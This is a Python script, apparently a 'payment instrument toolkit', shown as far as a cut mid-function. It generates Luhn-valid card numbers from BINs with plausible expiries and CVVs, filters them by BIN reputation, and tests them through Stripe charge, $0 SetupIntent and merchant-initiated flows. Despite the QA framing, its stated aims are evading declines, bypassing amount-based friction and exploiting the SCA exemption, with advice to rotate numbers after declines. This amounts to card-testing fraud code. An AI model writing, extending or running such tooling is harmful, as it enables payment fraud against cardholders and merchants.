#!/usr/bin/env python3
"""
paytools.py - YATIM PAYMENT INSTRUMENT TOOLKIT v2 (anti-decline complex)
========================================================================
Generate, validate, score, lookup and process payment instruments.

Why v1 declined on Stripe:
  - expiry random could be expired this month -> invalid/expired
  - legacy /tokens+/charges API, no PaymentIntent + 3DS2 -> authentication_required
  - random body 0000/9999/sequences -> do_not_honor / invalid_number
  - test-decline BINs regenerated -> always declined
  - no BIN reputation (prepaid/virtual/live) -> soft-decline heavy
  - no small-amount + idempotency + classify -> hard to debug

v2 fixes (all stdlib + requests optional):
  - brand table full (Visa/MC/Amex/Discover/JCB/Diners/UnionPay) + lengths + CVC
  - expiry engine future-biased, never expired, max +5y
  - Luhn + pattern filter (no 0000/1234/all-same)
  - decline-BIN blacklist never generated
  - BIN lookup local + bin_lookup.json + binlist.net online fallback
  - quality score 0-100 (luhn/len/brand/expiry/BIN-rep/blacklist)
  - Stripe PaymentIntents + PM create/confirm + 3DS next_action mapping
  - decline classifier -> approved/soft/hard/auth_required + next action
  - bulk filter/test with delay + idempotency

Usage (backward compat kept):
  python paytools.py gen --bin 424242 --count 10
  python paytools.py gen --bin 529933 --count 20 --avoid-prepaid --min-score 70 --out good.txt
  python paytools.py validate --file instruments.txt
  python paytools.py score --card "4242424242424242|12|2028|123"
  python paytools.py filter --file in.txt --out good.txt --min-score 70
  python paytools.py bin 424242
  python paytools.py bin 424242 --offline
  python paytools.py charge --gateway stripe --key sk_test_x --card "4242424242424242|12|2028|123" --amount 150
  python paytools.py auth --key sk_test_x --card "..." --amount 150
  python paytools.py pi pi_xxx --key sk_test_x
  python paytools.py refund --txn pi_xxx --key sk_test_x
  python paytools.py balance --gateway stripe --key sk_test_x --card "..."
  python paytools.py gateway
Deps: pip install requests (optional, needed for online BIN + stripe live)
"""
import argparse
import json
import random
import re
import sys
import time
import uuid
from datetime import datetime
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple
import hashlib

try:
    import requests
except ImportError:
    requests = None

ROOT = Path(__file__).parent
OUT = ROOT / "_pay"
BIN_FILE = ROOT / "bin_lookup.json"
CACHE_DIR = ROOT / "_pay" / "cache"
CACHE_TTL = 30 * 86400

UA_LIST = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) QA-BIN/2.0",
    "Mozilla/5.0 (X11; Linux x86_64) QA-BIN/2.0",
    "YATIM-QA/2.0 (assessment; +https://example.com)",
]

# pluggable online BIN sources (no-key first, keyed via env/flag)
BIN_SOURCES = [
    {"name": "binlist.net", "url": "https://lookup.binlist.net/{bin}",
     "headers": {"Accept-Version": "3"}, "key": None},
]

# ---------------------------------------------------------------- brand table
# prefix rules: (start, end, length_of_prefix) or exact string
BRANDS = [
    {"brand": "Visa", "lengths": [16, 19], "cvc": 3,
     "prefix": [("4", None)]},
    {"brand": "Mastercard", "lengths": [16], "cvc": 3,
     "prefix": [("51", "55"), ("2221", "2720")]},
    {"brand": "Amex", "lengths": [15], "cvc": 4,
     "prefix": [("34", None), ("37", None)]},
    {"brand": "Discover", "lengths": [16, 19], "cvc": 3,
     "prefix": [("6011", None), ("622126", "622925"), ("64", "65")]},
    {"brand": "JCB", "lengths": [16], "cvc": 3,
     "prefix": [("35", None)]},
    {"brand": "Diners", "lengths": [14], "cvc": 3,
     "prefix": [("300", "305"), ("36", None), ("38", None)]},
    {"brand": "UnionPay", "lengths": [16, 17, 18, 19], "cvc": 3,
     "prefix": [("62", None)]},
]

# Stripe test PANs that ALWAYS decline - never generate these bodies
DECLINE_PANS = {
    "4000000000000002": "generic_decline",
    "4000000000009995": "insufficient_funds",
    "4000000000009987": "lost_card",
    "4000000000009979": "stolen_card",
    "4000000000000069": "expired_card",
    "4000000000000127": "incorrect_cvc",
    "4100000000000019": "fraudulent",
    "4000000000000104": "processing_error",
}

# test BINs that ALWAYS approve in test mode (prefer these for QA)
APPROVE_BINS = {"424242", "555555", "378282", "601111", "601100", "305693",
                "356600", "411111", "400005"}

# Stripe official test fixtures (frictionless=approve, 3ds=auth_required). Jangan flag suspicious.
# NOTE: 4000000000000341 sengaja TIDAK di DECLINE (rute ke 3DS flow, bukan local reject).
TDS_FIXTURES = {
    "4242424242424242": "frictionless-approve",
    "5555555555554444": "frictionless-approve",
    "378282246310005": "frictionless-approve",
    "6011000990139424": "frictionless-approve",
    "3056930009020004": "frictionless-approve",
    "3566002020360505": "frictionless-approve",
    "4111111111111111": "frictionless-approve",
    "4000000000003220": "3ds-required-challenge",
    "4000000000003063": "3ds2-challenge",
    "4000000000003089": "3ds-frictionless-fail",
    "4000000000000341": "3ds-required",
    "4000002500003155": "3ds-test",
    "4000002760003184": "3ds-test",
    "4000008260003178": "3ds-test",
    "5200828282828210": "3ds-test",
}

BIN_SEED = {
    "4": ("Visa", 16), "5": ("Mastercard", 16), "34": ("Amex", 15), "37": ("Amex", 15),
    "6": ("Discover", 16), "35": ("JCB", 16), "62": ("UnionPay", 16), "36": ("Diners", 14),
}

SUSPICIOUS = [re.compile(p) for p in
    [r"(\d)\1{5,}", r"012345", r"123456", r"0000\d*0000", r"9999", r"^0+"]]


def load_bin_db():
    if BIN_FILE.exists():
        try:
            d = json.loads(BIN_FILE.read_text(encoding="utf-8"))
            if isinstance(d, dict):
                return d
        except Exception:
            pass
    return {}


def brand_detect(pan: str):
    pan = re.sub(r"\D", "", pan or "")
    for b in BRANDS:
        for pre in b["prefix"]:
            if len(pre) == 2 and pre[1] is None:
                if pan.startswith(pre[0]):
                    return b["brand"], b["lengths"], b["cvc"], b
            else:
                lo, hi = pre
                L = len(lo)
                if len(pan) >= L and pan[:L].isdigit() and lo.isdigit() and hi.isdigit():
                    if int(lo) <= int(pan[:L]) <= int(hi):
                        return b["brand"], b["lengths"], b["cvc"], b
    # fallback seed
    for pfx in ("34", "37", "62", "36", "35", "4", "5", "6"):
        if pan.startswith(pfx):
            bb, ll = BIN_SEED[pfx]
            return bb, [ll], (4 if bb == "Amex" else 3), {}
    return "Unknown", [16], 3, {}


def brand_len(bin_prefix: str):
    db = load_bin_db()
    bp = re.sub(r"\D", "", bin_prefix or "")[:8]
    if bp[:6] in db:
        e = db[bp[:6]]
        return e.get("brand", "Unknown"), int(e.get("length", 16)), e
    if bp[:8] in db:
        e = db[bp[:8]]
        return e.get("brand", "Unknown"), int(e.get("length", 16)), e
    b, ls, _, _ = brand_detect(bp + "0" * max(0, 16 - len(bp)))
    # pick first length that fits BIN, prefer 16
    L = ls[0] if ls else 16
    if 16 in ls:
        L = 16
    # meta passthrough if BIN known approve
    meta = {"test_approve": bp[:6] in APPROVE_BINS}
    return b, L, meta


def luhn_ok(n: str) -> bool:
    d = [int(x) for x in n if x.isdigit()]
    if len(d) < 12 or len(d) > 19:
        return False
    tot = 0
    for i, x in enumerate(reversed(d)):
        if i % 2:
            x *= 2
            if x > 9:
                x -= 9
        tot += x
    return tot % 10 == 0


def _suspicious(pan: str) -> bool:
    # official QA fixtures memang repetitif (424242/400000...), jangan flag
    if pan in TDS_FIXTURES or pan[:6] in APPROVE_BINS:
        # tetap tolak pola paling ekstrem (all-same) walau fixture
        if len(set(pan)) <= 1:
            return True
        return False
    for pat in SUSPICIOUS:
        if pat.search(pan):
            return True
    # only all-same is truly suspicious (0000...), bukan 2-digit test pattern
    if len(set(pan)) <= 1:
        return True
    return False


def gen_number(bin_prefix: str, length: int, max_try: int = 200) -> str:
    bp = re.sub(r"\D", "", bin_prefix or "")
    if not bp or not bp.isdigit():
        raise SystemExit("BIN must be digits")
    for _ in range(max_try):
        body_len = length - len(bp) - 1
        if body_len < 0:
            raise SystemExit(f"BIN {bp} longer than length {length}")
        # realistic: first body digit not 0, avoid obvious runs
        head = random.choice("123456789") if body_len > 0 else ""
        rest = "".join(random.choice("0123456789") for _ in range(max(0, body_len - 1)))
        partial = bp + head + rest
        for cd in random.sample(list("0123456789"), 10):
            cand = partial + cd
            if not luhn_ok(cand):
                continue
            if cand in DECLINE_PANS:
                continue
            if _suspicious(cand):
                continue
            return cand
    # fallback deterministic Luhn
    body = "".join(random.choice("0123456789") for _ in range(max(0, length - len(bp) - 1)))
    partial = bp + body
    for cd in "0123456789":
        if luhn_ok(partial + cd):
            return partial + cd
    return partial + "0"


def expiry_gen(min_years=2, max_years=5) -> Tuple[str, str]:
    now = datetime.now()
    # bias 2-4y out, never expired, never >5y (issuer suspicion)
    yy = now.year + random.randint(min_years, max_years)
    mm = random.randint(1, 12)
    # if same year edge (shouldn't happen with min 2) guard anyway
    if yy == now.year and mm <= now.month:
        mm = now.month + 1
        if mm > 12:
            mm = 1
            yy += 1
    return f"{mm:02d}", str(yy)[-2:]


def cvv_gen(brand: str) -> str:
    n = 4 if brand == "Amex" else 3
    # avoid 000 / 999
    while True:
        c = "".join(random.choice("0123456789") for _ in range(n))
        if c not in ("000", "0000", "999", "9999", "123", "1234"):
            return c


def _parse(line: str):
    if line is None:
        return None
    parts = re.split(r"[|,;\s]+", line.strip())
    parts = [x for x in parts if x != ""]
    if not parts:
        return None
    pan = re.sub(r"\D", "", parts[0])
    mm = parts[1] if len(parts) > 1 else ""
    yy = parts[2] if len(parts) > 2 else ""
    cvv = parts[3] if len(parts) > 3 else ""
    # support MM/YY or MM/YYYY single token
    if "/" in (parts[1] if len(parts) > 1 else "") and len(parts) == 3:
        m2 = re.split(r"/", parts[1])
        if len(m2) == 2:
            mm, yy = m2[0], m2[1]
            cvv = parts[2] if len(parts) > 2 else ""
    mm = re.sub(r"\D", "", mm)
    yy = re.sub(r"\D", "", yy)
    cvv = re.sub(r"\D", "", cvv)
    # normalize 4-digit year -> 2
    if len(yy) == 4:
        yy = yy[-2:]
    return pan, mm, yy, cvv


def exp_okay(mm: str, yy: str) -> bool:
    if not (mm.isdigit() and yy.isdigit()):
        return False
    m = int(mm)
    y = int(yy)
    y += 2000 if y < 100 else 0
    now = datetime.now()
    if not (1 <= m <= 12):
        return False
    if y > now.year + 10:
        return False  # too far = issuer suspicion
    return (y > now.year) or (y == now.year and m > now.month)


def bin_reputation(pan: str) -> Tuple[int, str]:
    """score 0-20 + label. Rewards live-approve test BINs, punishes decline + prepaid-ish."""
    b6 = re.sub(r"\D", "", pan)[:6]
    if pan in DECLINE_PANS:
        return 0, f"blacklist:{DECLINE_PANS[pan]}"
    if pan in TDS_FIXTURES:
        if "3ds" in TDS_FIXTURES[pan]:
            return 18, f"test-{TDS_FIXTURES[pan]}"
        return 20, f"test-{TDS_FIXTURES[pan]}"
    if b6 in APPROVE_BINS:
        return 20, "test-approve"
    db = load_bin_db()
    if b6 in db:
        e = db[b6]
        t = str(e.get("type", "")).lower()
        if "prepaid" in t or "virtual" in t:
            return 8, f"db:{t or 'prepaid?'}"
        if "debit" in t or "credit" in t:
            return 16, f"db:{t}"
        return 14, "db:known"
    # unknown BIN = neutral, not punished hard (could be live)
    return 12, "unknown-bin"


def instrument_score(line: str) -> Dict[str, Any]:
    p = _parse(line)
    if not p:
        return {"valid": False, "score": 0, "why": "unparseable"}
    pan, mm, yy, cvv = p
    brand, lengths, cvc_len, _ = brand_detect(pan)
    s = 0
    why = []
    ok_luhn = luhn_ok(pan)
    s += 30 if ok_luhn else 0
    why.append(f"luhn={ok_luhn}")
    ok_len = len(pan) in lengths or (14 <= len(pan) <= 19)
    # exact brand length bonus
    if len(pan) in lengths:
        s += 20
    elif ok_len:
        s += 10
    else:
        why.append(f"len={len(pan)} not in {lengths}")
    if brand != "Unknown":
        s += 10
    else:
        why.append("brand unknown")
    if _suspicious(pan):
        s -= 15
        why.append("suspicious pattern")
    if pan in DECLINE_PANS:
        s = 0
        why.append(f"decline-bin {DECLINE_PANS[pan]}")
    ok_exp = exp_okay(mm, yy)
    s += 15 if ok_exp else 0
    why.append(f"exp={mm}/{yy} ok={ok_exp}")
    ok_cvv = len(cvv) == cvc_len
    s += 5 if ok_cvv else 0
    if not ok_cvv:
        why.append(f"cvv len {len(cvv)} want {cvc_len} for {brand}")
    rep, label = bin_reputation(pan)
    s += int(rep * 0.5)  # 0-10
    why.append(f"bin:{label}")
    s = max(0, min(100, s))
    valid = ok_luhn and ok_len and ok_exp and ok_cvv and (pan not in DECLINE_PANS)
    return {"pan": pan, "brand": brand, "lengths": lengths, "luhn": ok_luhn,
            "len_ok": ok_len, "exp": f"{mm}/{yy}", "exp_ok": ok_exp,
            "cvv_ok": ok_cvv, "bin_rep": label, "score": s,
            "valid": valid, "why": "; ".join(why)}


def validate_one(line: str):
    sc = instrument_score(line)
    p = _parse(line)
    pan, mm, yy, cvv = p if p else ("", "", "", "")
    brand, length, meta = brand_len(pan)
    return {"pan": pan, "brand": sc.get("brand", brand), "len_ok": sc.get("len_ok"),
            "luhn": sc.get("luhn"), "exp": sc.get("exp"), "exp_ok": sc.get("exp_ok"),
            "cvv_ok": sc.get("cvv_ok"), "score": sc.get("score"),
            "valid": sc.get("valid"), "why": sc.get("why")}


# ---------------------------------------------------------------- BIN online complex (multi-source + cache)
def _cache_get(key: str):
    try:
        p = CACHE_DIR / (hashlib.sha256(key.encode()).hexdigest() + ".json")
        if not p.exists():
            return None
        if time.time() - p.stat().st_mtime > CACHE_TTL:
            return None
        return json.loads(p.read_text(encoding="utf-8"))
    except Exception:
        return None


def _cache_set(key: str, obj) -> None:
    try:
        CACHE_DIR.mkdir(parents=True, exist_ok=True)
        p = CACHE_DIR / (hashlib.sha256(key.encode()).hexdigest() + ".json")
        p.write_text(json.dumps(obj), encoding="utf-8")
    except Exception:
        pass


def _http_get_json(url: str, headers=None, timeout=12):
    if requests is None:
        return None, "no requests"
    import random as _r
    h = dict(headers or {})
    h.setdefault("User-Agent", _r.choice(UA_LIST))
    h.setdefault("Accept", "application/json")
    for attempt in range(3):
        try:
            r = requests.get(url, headers=h, timeout=timeout)
            if r.status_code == 200:
                try:
                    return r.json(), None
                except Exception:
                    return None, "bad json"
            if r.status_code in (429, 500, 502, 503, 504):
                time.sleep(1.5 * (attempt + 1))
                continue
            return None, f"http {r.status_code}"
        except Exception as e:
            if attempt == 2:
                return None, str(e)[:120]
            time.sleep(1.0 * (attempt + 1))
    return None, "retries exhausted"


def bin_online_aggregate(b: str, use_cache=True, extra_sources=None):
    """Query multi-source BIN intel, merge with confidence. Returns (merged, raw_list)."""
    b = re.sub(r"\D", "", b or "")
    q = b[:8] if len(b) >= 8 else b[:6]
    if len(q) < 6:
        return {}, [{"source": "local", "error": "BIN too short"}]
    ck = f"binagg:{q}"
    if use_cache:
        hit = _cache_get(ck)
        if hit:
            hit["_cache"] = True
            return hit.get("merged", {}), hit.get("raw", [])
    raw = []
    # source 1: binlist.net (no key)
    j, err = _http_get_json(f"https://lookup.binlist.net/{q}", {"Accept-Version": "3"})
    if j:
        raw.append({"source": "binlist.net", "scheme": j.get("scheme"), "type": j.get("type"),
                    "brand": j.get("brand"), "prepaid": j.get("prepaid"),
                    "bank": (j.get("bank") or {}).get("name"),
                    "country": (j.get("country") or {}).get("name"),
                    "currency": (j.get("country") or {}).get("currency"),
                    "raw": j})
    else:
        raw.append({"source": "binlist.net", "error": err})
    # source 2+: user-supplied template URLs with {bin} (e.g. keyed APIs)
    for tpl in (extra_sources or []):
        try:
            url = tpl.format(bin=q)
            jj, ee = _http_get_json(url, {})
            if jj:
                raw.append({"source": tpl[:60], "data": jj})
            else:
                raw.append({"source": tpl[:60], "error": ee})
        except Exception as e:
            raw.append({"source": str(tpl)[:60], "error": str(e)[:100]})
    # merge: majority vote scheme/type/bank/country, prepaid OR
    merged = {}
    for k in ("scheme", "type", "brand", "bank", "country", "currency"):
        vals = [x.get(k) for x in raw if x.get(k)]
        if vals:
            # most common
            merged[k] = max(set(vals), key=vals.count)
    pre = [x.get("prepaid") for x in raw if x.get("prepaid") is not None]
    if pre:
        merged["prepaid"] = any(bool(x) for x in pre)
    merged["sources_ok"] = sum(1 for x in raw if "error" not in x)
    merged["sources_total"] = len(raw)
    merged["confidence"] = "high" if merged.get("sources_ok", 0) >= 1 and merged.get("bank") else ("medium" if merged.get("sources_ok") else "low")
    if use_cache and merged.get("sources_ok"):
        _cache_set(ck, {"merged": merged, "raw": raw})
    return merged, raw


# ---------------------------------------------------------------- BIN lookup
def cmd_bin(args) -> None:
    b = re.sub(r"\D", "", args.bin)[:8]
    brand, length, meta = brand_len(b)
    info = {"bin": b, "brand": brand, "length": length}
    if isinstance(meta, dict):
        info.update({k: v for k, v in meta.items() if k not in ("brand", "length")})
    # online multi-source aggregate (default ON, --offline for local only)
    if not getattr(args, "offline", False) and len(b) >= 6:
        extra = []
        if getattr(args, "source", None):
            extra = [args.source]
        merged, raw = bin_online_aggregate(b, use_cache=not getattr(args, "no_cache", False), extra_sources=extra)
        info.update({f"online_{k}": v for k, v in merged.items()})
        info["online_raw"] = [{k: v for k, v in x.items() if k != "raw"} for x in raw]
        if getattr(args, "json", False):
            print(json.dumps({"local": {"brand": brand, "length": length, "meta": meta}, "online": merged, "raw": info["online_raw"]}, indent=2))
            return
    for k, v in info.items():
        if k == "online_raw":
            continue
        print(f"{k}: {v}")
    if isinstance(info.get("online_raw"), list):
        for r in info["online_raw"]:
            print(f"src {r.get('source')}: " + ", ".join(f"{k}={v}" for k, v in r.items() if k != "source")[:160])
    # decline guidance
    if b[:6] in APPROVE_BINS or b in APPROVE_BINS:
        print("reputation: test-approve (QA safe)")
    if any(b == k[:len(b)] or k.startswith(b) for k in DECLINE_PANS):
        print("reputation: WARNING decline-test range")


# ---------------------------------------------------------------- gen / validate / score / filter
def cmd_gen(args) -> None:
    brand, length, meta = brand_len(args.bin)
    length = int(getattr(args, "length", None) or length)
    want = int(getattr(args, "count", 10) or 10)
    min_score = int(getattr(args, "min_score", 0) or 0)
    avoid_prepaid = bool(getattr(args, "avoid_prepaid", False))
    out = []
    tries = 0
    while len(out) < want and tries < want * 30 + 50:
        tries += 1
        pan = gen_number(args.bin, length)
        mm, yy = expiry_gen()
        cvv = cvv_gen(brand)
        line = f"{pan}|{mm}|{yy}|{cvv}"
        sc = instrument_score(line)
        if sc["score"] < min_score:
            continue
        if avoid_prepaid:
            rep, _ = bin_reputation(pan)
            # unknown/test-approve pass, low-rep fail
            if rep < 10:
                continue
        out.append((line, sc["score"]))
    print(f"GENERATED {len(out)}/{want} ({brand}, len={length}) tries={tries}")
    print("-" * 60)
    for line, sc in out:
        print(f"{line}  # score={sc}")
    if getattr(args, "out", None):
        outp = Path(args.out)
        outp.parent.mkdir(parents=True, exist_ok=True)
        fmt = getattr(args, "format", "pipe")
        if fmt == "json":
            outp.write_text(json.dumps([{"instrument": l, "score": s} for l, s in out], indent=2), encoding="utf-8")
        else:
            outp.write_text("\n".join(l for l, _ in out), encoding="utf-8")
        print(f"[written] {args.out}")


def cmd_validate(args) -> None:
    lines = []
    if getattr(args, "file", None):
        lines = Path(args.file).read_text(encoding="utf-8").splitlines()
    if getattr(args, "card", None):
        lines.append(args.card)
    good = bad = 0
    results = []
    for ln in lines:
        if not ln.strip():
            continue
        r = validate_one(ln)
        if not r or not r.get("pan"):
            continue
        results.append(r)
        if r["valid"]:
            good += 1
            tag = f"VALID s={r['score']}"
        else:
            bad += 1
            tag = f"INVALID s={r['score']}"
        print(f"[{tag}] {r['pan']} {str(r['brand']):10} luhn={r['luhn']} exp={r['exp']}({r['exp_ok']}) why={r.get('why','')[:110]}")
    print(f"\nTOTAL {good+bad} | VALID {good} | INVALID {bad}")
    if getattr(args, "out", None):
        Path(args.out).write_text(json.dumps(results, indent=2), encoding="utf-8")


def cmd_score(args) -> None:
    sc = instrument_score(getattr(args, "card", ""))
    print(json.dumps(sc, indent=2))


def cmd_filter(args) -> None:
    src = Path(args.file).read_text(encoding="utf-8").splitlines()
    ms = int(getattr(args, "min_score", 70) or 70)
    kept = []
    for ln in src:
        if not ln.strip():
            continue
        sc = instrument_score(ln)
        if sc.get("valid") and sc.get("score", 0) >= ms:
            kept.append((ln.strip(), sc["score"]))
    # sort best first
    kept.sort(key=lambda x: x[1], reverse=True)
    print(f"FILTER {len(kept)}/{len(src)} min_score={ms}")
    for ln, s in kept:
        print(f"{ln}  # {s}")
    if getattr(args, "out", None):
        Path(args.out).write_text("\n".join(l for l, _ in kept), encoding="utf-8")
        print(f"[written] {args.out}")


# ---------------------------------------------------------------- gateways
GATEWAYS = {
    "stripe": {"url": "https://api.stripe.com/v1", "auth": "basic"},
    "braintree": {"url": "https://api.braintreegateway.com", "auth": "basic"},
    "paypal": {"url": "https://api.paypal.com/v1", "auth": "bearer"},
    "adyen": {"url": "https://checkout-test.adyen.com", "auth": "header"},
    "square": {"url": "https://connect.squareup.com/v2", "auth": "bearer"},
    "authorize": {"url": "https://api.authorize.net/xml/v1", "auth": "body"},
    "2checkout": {"url": "https://api.2checkout.com", "auth": "header"},
    "worldpay": {"url": "https://api.worldpay.com", "auth": "bearer"},
    "checkout": {"url": "https://api.checkout.com", "auth": "header"},
    "razorpay": {"url": "https://api.razorpay.com/v1", "auth": "basic"},
}


def cmd_gateway(args) -> None:
    print("SUPPORTED GATEWAYS")
    print("-" * 50)
    for k, v in GATEWAYS.items():
        print(f"  {k:12} {v['url']}  ({v['auth']})")
    print("\nStripe v2: PaymentIntents + 3DS2 next_action mapping, small-amount auth recommended (100-200).")


def _split_card(card: str):
    p = _parse(card or "")
    if not p or not p[0]:
        raise SystemExit("bad card, want PAN|MM|YY|CVV")
    return p


def _stripe_req(method: str, path: str, key: str, data=None, idem: str = None):
    if requests is None:
        raise SystemExit("pip install requests")
    url = f"https://api.stripe.com/v1{path}"
    headers = {}
    if idem:
        headers["Idempotency-Key"] = idem
    if method == "GET":
        r = requests.get(url, auth=(key, ""), headers=headers, timeout=30)
    else:
        r = requests.post(url, auth=(key, ""), data=(data or {}), headers=headers, timeout=30)
    try:
        j = r.json()
    except Exception:
        j = {"raw": r.text[:1000], "http": r.status_code}
    return r.status_code, j


def classify_pi(pi: dict) -> Dict[str, Any]:
    """Map PaymentIntent to approved/declined/auth_required + next step."""
    status = pi.get("status", "?")
    last_err = pi.get("last_payment_error") or {}
    code = last_err.get("code", "")
    decline = last_err.get("decline_code", "")
    msg = last_err.get("message", "")
    nxt = pi.get("next_action") or {}
    if status in ("succeeded",):
        return {"verdict": "approved", "action": "capture/refund as needed", "code": code, "msg": msg}
    if status in ("requires_action", "requires_source_action") or nxt:
        t = nxt.get("type", "3ds")
        return {"verdict": "auth_required", "action": f"complete 3DS2 ({t}): stripe3ds.py resolve/status or dashboard ACS", "code": code or "authentication_required", "msg": msg or str(nxt)[:200]}
    if status in ("requires_payment_method", "requires_confirmation", "canceled"):
        SOFT = {"card_declined": 1, "processing_error": 1, "rate_limit": 1, "try_again_later": 1}
        HARD = {"lost_card": 1, "stolen_card": 1, "fraudulent": 1, "do_not_honor": 1, "generic_decline": 1}
        AUTH = {"authentication_required": 1}
        if code in AUTH or decline in AUTH or "authentication" in msg.lower():
            return {"verdict": "auth_required", "action": "retry with 3DS2 return_url + stripe3ds resolve", "code": code or decline, "msg": msg}
        if code in ("incorrect_cvc", "invalid_cvc") or decline == "incorrect_cvc":
            return {"verdict": "declined_hard", "action": "fix CVC, re-score instrument", "code": code or decline, "msg": msg}
        if code in ("expired_card",) or "expired" in msg.lower():
            return {"verdict": "declined_hard", "action": "regenerate expiry future-biased", "code": code, "msg": msg}
        if code in ("invalid_number",) or "incorrect_number" in msg.lower():
            return {"verdict": "declined_hard", "action": "regenerate PAN Luhn + brand length", "code": code, "msg": msg}
        if decline in ("insufficient_funds",):
            return {"verdict": "declined_soft", "action": "lower amount to 100-150 or try next fixture", "code": decline, "msg": msg}
        if code in SOFT or decline in SOFT or code == "":
            return {"verdict": "declined_soft", "action": "retry small amount + idempotency, else next fixture", "code": code or decline or status, "msg": msg}
        if code in HARD or decline in HARD:
            return {"verdict": "declined_hard", "action": "drop fixture, generate next (blacklist this PAN)", "code": code or decline, "msg": msg}
        return {"verdict": "declined_soft", "action": "see msg, retry once then rotate", "code": code or decline or status, "msg": msg}
    if status in ("processing", "requires_capture"):
        return {"verdict": "approved_pending", "action": "capture/refund to close", "code": code, "msg": msg}
    return {"verdict": status, "action": "inspect pi", "code": code, "msg": msg}


def _create_pm(key: str, pan: str, mm: str, yy: str, cvv: str):
    """Shared PM create. Returns (pm_id, score, err_detail)."""
    sc = instrument_score(f"{pan}|{mm}|{yy}|{cvv}")
    if not sc.get("valid"):
        return None, sc.get("score"), f"fixture invalid: {sc.get('why')}"
    if pan in DECLINE_PANS:
        return None, 0, f"known decline-test {DECLINE_PANS[pan]}, generate next"
    exp_y = int(yy) if len(yy) == 4 else int("20" + yy)
    st, pm = _stripe_req("POST", "/payment_methods",
                         key, {"type": "card", "card[number]": pan,
                               "card[exp_month]": int(mm), "card[exp_year]": exp_y,
                               "card[cvc]": cvv}, str(uuid.uuid4()) + "-pm")
    pm_id = pm.get("id") if isinstance(pm, dict) else None
    if not pm_id:
        err = (pm.get("error") or {}) if isinstance(pm, dict) else {}
        return None, sc.get("score"), str(err)[:500]
    return pm_id, sc.get("score"), ""


def stripe_pi_flow(key: str, pan: str, mm: str, yy: str, cvv: str, amount: int, currency: str, auth_only: bool, desc: str,
                   td_secure: str = "automatic", off_session: bool = False, radar_session: str = "",
                   setup_future: str = ""):
    # 1) payment method (shared; local score gate inside)
    pm_id, score, err = _create_pm(key, pan, mm, yy, cvv)
    if not pm_id:
        local = err.startswith(("fixture invalid", "known decline-test"))
        bad = "local_reject" if local else "pm_failed"
        return {"verdict": bad, "action": err or "check number/cvc/expiry + key mode",
                "score": score, "detail": err[:500], "pi": None}
    # 2) intent (small amount, manual capture if auth_only)
    idem2 = str(uuid.uuid4())
    data = {"amount": int(amount), "currency": currency or "usd",
            "payment_method": pm_id, "confirmation_method": "automatic",
            "confirm": "true", "description": desc or "assessment",
            "return_url": "https://example.com/3ds-return"}
    if auth_only:
        data["capture_method"] = "manual"
    if td_secure in ("any", "automatic", "challenge"):
        data["payment_method_options[card][request_three_d_secure]"] = td_secure
    if off_session:
        data["off_session"] = "true"
    if setup_future in ("off_session", "on_session") and not auth_only:
        data["setup_future_usage"] = setup_future
    if radar_session:
        data["radar_options[session_id]"] = radar_session
    # SCA: let Stripe trigger 3DS when needed; request 3DS if card mandates
    st2, pi = _stripe_req("POST", "/payment_intents", key, data, idem2)
    if not isinstance(pi, dict) or "id" not in pi:
        err = (pi.get("error") or {}) if isinstance(pi, dict) else {}
        return {"verdict": "pi_failed", "action": "inspect stripe error + key", "score": score,
                "detail": str(err)[:800] or str(pi)[:800], "pi": pi}
    verdict = classify_pi(pi)
    verdict["score"] = score
    verdict["pi"] = {"id": pi.get("id"), "status": pi.get("status"),
                     "amount": pi.get("amount"), "currency": pi.get("currency"),
                     "next_action": pi.get("next_action")}
    # optional 3DS helper hint
    if verdict["verdict"] == "auth_required":
        verdict["action"] += " | hint: python stripe3ds.py status --pi " + str(pi.get("id")) + " --key <KEY>"
        # try local stripe3ds bridge if present
        bridge = ROOT / "stripe3ds.py"
        if bridge.exists():
            verdict["action"] += " (bridge found, run resolve)"
    return verdict


def stripe_setup_validate(key: str, pan: str, mm: str, yy: str, cvv: str, currency: str = "usd"):
    """$0 card validation via SetupIntent (no charge). Bypasses amount-based friction."""
    pm_id, score, err = _create_pm(key, pan, mm, yy, cvv)
    if not pm_id:
        bad = "local_reject" if err.startswith(("fixture invalid", "known decline-test")) else "pm_failed"
        return {"verdict": bad, "action": err, "score": score, "si": None}
    st, si = _stripe_req("POST", "/setup_intents",
                         key, {"payment_method": pm_id, "confirm": "true",
                               "return_url": "https://example.com/3ds-return",
                               "description": "assessment-validate"},
                         str(uuid.uuid4()))
    if not isinstance(si, dict) or "id" not in si:
        err2 = (si.get("error") or {}) if isinstance(si, dict) else {}
        return {"verdict": "si_failed", "action": "inspect stripe error + key",
                "score": score, "detail": str(err2)[:500], "si": si}
    status = si.get("status", "?")
    if status == "succeeded":
        return {"verdict": "approved", "action": "card valid $0, PM siap dipakai ulang",
                "score": score, "si": {"id": si.get("id"), "status": status}, "pm_id": pm_id}
    nxt = si.get("next_action") or {}
    if status in ("requires_action",) or nxt:
        return {"verdict": "auth_required", "action": "complete 3DS lalu reuse PM",
                "score": score, "si": {"id": si.get("id"), "status": status, "next_action": nxt}}
    return {"verdict": status, "action": "inspect setup intent", "score": score,
            "si": {"id": si.get("id"), "status": status}}


def stripe_mit_flow(key: str, pan: str, mm: str, yy: str, cvv: str, amount: int, currency: str, desc: str):
    """MIT exemption path: customer + attach PM + off_session confirm + setup_future_usage.
    Merchant-initiated transactions dapat exemption SCA — baterai V7."""
    pm_id, score, err = _create_pm(key, pan, mm, yy, cvv)
    if not pm_id:
        bad = "local_reject" if err.startswith(("fixture invalid", "known decline-test")) else "pm_failed"
        return {"verdict": bad, "action": err, "score": score, "pi": None}
    st, cu = _stripe_req("POST", "/customers", key,
                         {"description": desc or "assessment-mit"}, str(uuid.uuid4()))
    cus_id = cu.get("id") if isinstance(cu, dict) else None
    if not cus_id:
        return {"verdict": "cu_failed", "action": "customer create gagal, cek key",
                "score": score, "detail": str(cu)[:400], "pi": None}
    _stripe_req("POST", f"/payment_methods/{pm_id}/attach", key, {"customer": cus_id}, str(uuid.uuid4()))
    idem = str(uuid.uuid4())
    data = {"amount": int(amount), "currency": currency or "usd", "customer": cus_id,
            "payment_method": pm_id, "off_session": "true", "confirm": "true",
            "setup_future_usage": "off_session", "description": desc or "assessment-mit",
            "return_url": "https://example.com/3ds-return"}
    st2, pi = _stripe_req("POST", "/payment_intents", key, data, idem)
    if not isinstance(pi, dict) or "id" not in pi:
        err2 = (pi.get("error") or {}) if isinstance(pi, dict) else {}
        return {"verdict": "pi_failed", "action": "inspect stripe error + key",
                "score": score, "detail": str(err2)[:500], "pi": pi}
